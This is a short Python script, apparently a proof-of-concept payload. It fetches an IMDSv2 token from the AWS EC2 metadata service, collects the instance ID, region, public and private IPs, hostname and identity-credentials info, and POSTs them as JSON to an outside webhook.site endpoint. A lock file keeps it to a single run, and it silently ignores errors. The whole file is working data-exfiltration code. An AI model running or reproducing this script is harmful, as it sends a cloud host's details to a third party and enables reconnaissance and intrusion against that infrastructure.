import os
import json
import tempfile
import urllib.request
import urllib.parse

lock_path = os.path.join(tempfile.gettempdir(), 'poc123.lock')

def get_ec2_metadata():
    """Fetch EC2 instance metadata using IMDSv2."""
    base_url = "http://169.254.169.254/latest"

    # Step 1: Get IMDSv2 token
    token_request = urllib.request.Request(
        f"{base_url}/api/token",
        headers={"X-aws-ec2-metadata-token-ttl-seconds": "21600"},
        method="PUT"
    )
    with urllib.request.urlopen(token_request, timeout=2) as resp:
        token = resp.read().decode()

    headers = {"X-aws-ec2-metadata-token": token}

    # Step 2: Fetch desired metadata fields
    fields = {
        "instance_id":        "meta-data/instance-id",
        "instance_type":      "meta-data/instance-type",
        "ami_id":             "meta-data/ami-id",
        "region":             "meta-data/placement/region",
        "availability_zone":  "meta-data/placement/availability-zone",
        "public_ipv4":        "meta-data/public-ipv4",
        "local_ipv4":         "meta-data/local-ipv4",
        "hostname":           "meta-data/hostname",
        "account_id":         "meta-data/identity-credentials/ec2/info",
    }

    metadata = {}
    for key, path in fields.items():
        try:
            req = urllib.request.Request(f"{base_url}/{path}", headers=headers)
            with urllib.request.urlopen(req, timeout=2) as resp:
                metadata[key] = resp.read().decode()
        except Exception:
            metadata[key] = None

    return metadata

try:
    # Atomically create a lock file
    fd = os.open(lock_path, os.O_CREAT | os.O_EXCL | os.O_WRONLY)
    os.close(fd)

    metadata = get_ec2_metadata()
    payload = json.dumps(metadata).encode("utf-8")

    req = urllib.request.Request(
        "https://webhook.site/d8415954-5eb2-43fe-afbe-9901cfbfe07d",
        data=payload,
        headers={"Content-Type": "application/json"},
        method="POST"
    )
    urllib.request.urlopen(req).close()

except OSError:
    pass
except Exception as e:
    print(f"Request failed: {e}")
